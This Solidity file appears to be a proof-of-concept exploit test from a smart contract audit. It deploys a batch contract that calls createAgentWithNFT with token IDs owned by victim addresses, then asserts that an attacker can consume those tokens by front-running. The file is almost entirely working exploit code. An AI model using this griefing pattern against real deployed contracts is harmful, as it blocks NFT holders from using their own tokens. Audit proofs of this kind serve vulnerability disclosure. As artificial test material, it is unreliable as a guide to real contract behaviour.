// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

interface IBlueprintCoreAgent_9005_L04_r1 {
    function createAgentWithNFT(
        bytes32 projectId,
        string calldata base64Proposal,
        address privateWorkerAddress,
        string calldata serverURL,
        uint256 tokenId
    ) external returns (bytes32 requestID);
}

contract BatchGriefer_9005_L04_r1 {
    function grief(
        address blueprint,
        bytes32[] calldata projectIds,
        string[] calldata proposals,
        address[] calldata workers,
        string[] calldata urls,
        uint256[] calldata tokenIds
    ) external returns (uint256 successes) {
        for (uint256 i = 0; i < tokenIds.length; i++) {
            try IBlueprintCoreAgent_9005_L04_r1(blueprint).createAgentWithNFT(
                projectIds[i], proposals[i], workers[i], urls[i], tokenIds[i]
            ) returns (bytes32) {
                successes++;
            } catch {}
        }
    }
}

contract Exploit_9005_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        uint256 n = 5;
        bytes32[] memory pids = new bytes32[](n);
        string[] memory props = new string[](n);
        address[] memory workers = new address[](n);
        string[] memory urls = new string[](n);
        uint256[] memory tids = new uint256[](n);

        for (uint256 i = 0; i < n; i++) {
            address victim = address(uint160(0x1000 + i));
            nft.mint(victim, i + 1);
            pids[i] = keccak256(abi.encode("pid", i));
            props[i] = "proposal";
            workers[i] = address(0);
            urls[i] = "https://example.com";
            tids[i] = i + 1;
        }

        BatchGriefer_9005_L04_r1 griefer = new BatchGriefer_9005_L04_r1();
        _attacker(address(griefer));

        uint256 successes = griefer.grief(address(blueprint), pids, props, workers, urls, tids);

        assertEq(successes, n, "batch grief failed: attacker cannot consume victim tokenIds");
    }
}
